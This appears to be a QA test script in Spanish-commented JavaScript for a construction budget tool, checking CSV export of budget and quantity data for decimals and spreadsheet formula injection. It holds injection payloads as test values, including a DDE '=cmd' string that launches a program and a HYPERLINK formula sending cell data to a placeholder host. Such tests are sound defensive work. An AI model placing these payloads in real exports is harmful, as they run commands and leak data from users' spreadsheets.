/* QA-01 · CSV de presupuesto y de cantidades: decimales y fórmulas. Sin navegador. */
const B=require('../../js/budget-core.js'),P=require('../../js/budget-presentation.js'),S=require('../../js/quantity-schedule-core.js');
const item=(id,description,value,unitPrice)=>B.createItem({id,description,quantity:B.quantityFrom7A({value,unit:'m2',status:'measured',complete:true,ref:{scope:'room',id:'r',metric:'x'}}),...B.manualPrice({unitPrice,label:'=cmd|" /C calc"!A0',asOf:'2026-12-01'})});
const b={...B.createBudget({id:'b',subject:{type:'project',id:'p'},title:'t',taxRatePercent:21}),items:[item('i1','=HYPERLINK("http://ejemplo.invalid/?"&K2;"ver")',12.345,1.234)]};
const rows=P.toCsv(b,{delimiter:';',bom:true}).trim().split('\r\n');const h=rows[0].split(';');
console.log('budget:',rows[1]);console.log('columnas cantidad/precio/neto:',['quantity_value','unit_price_eur','subtotal_net_eur'].map(k=>k+' #'+h.indexOf(k)).join(', '));
const s={rooms:[],floors:[{name:'=1+1',areaM2:12.345,rooms:[],status:'measured'}],walls:[],openings:[],furniture:[{name:'@SUM(A1:A9)',count:2}]};
console.log('cantidades:',S.csv(s,{statusText:x=>x}).split('\r\n').slice(1).join('\n'));
require('fs').writeFileSync(__dirname+'/lo/presupuesto.csv',P.toCsv({...b,items:[item('i1','Pavimento',12.345,1.234),item('i2','Rodapié',10.5,3.25)]},{delimiter:';',bom:true}));
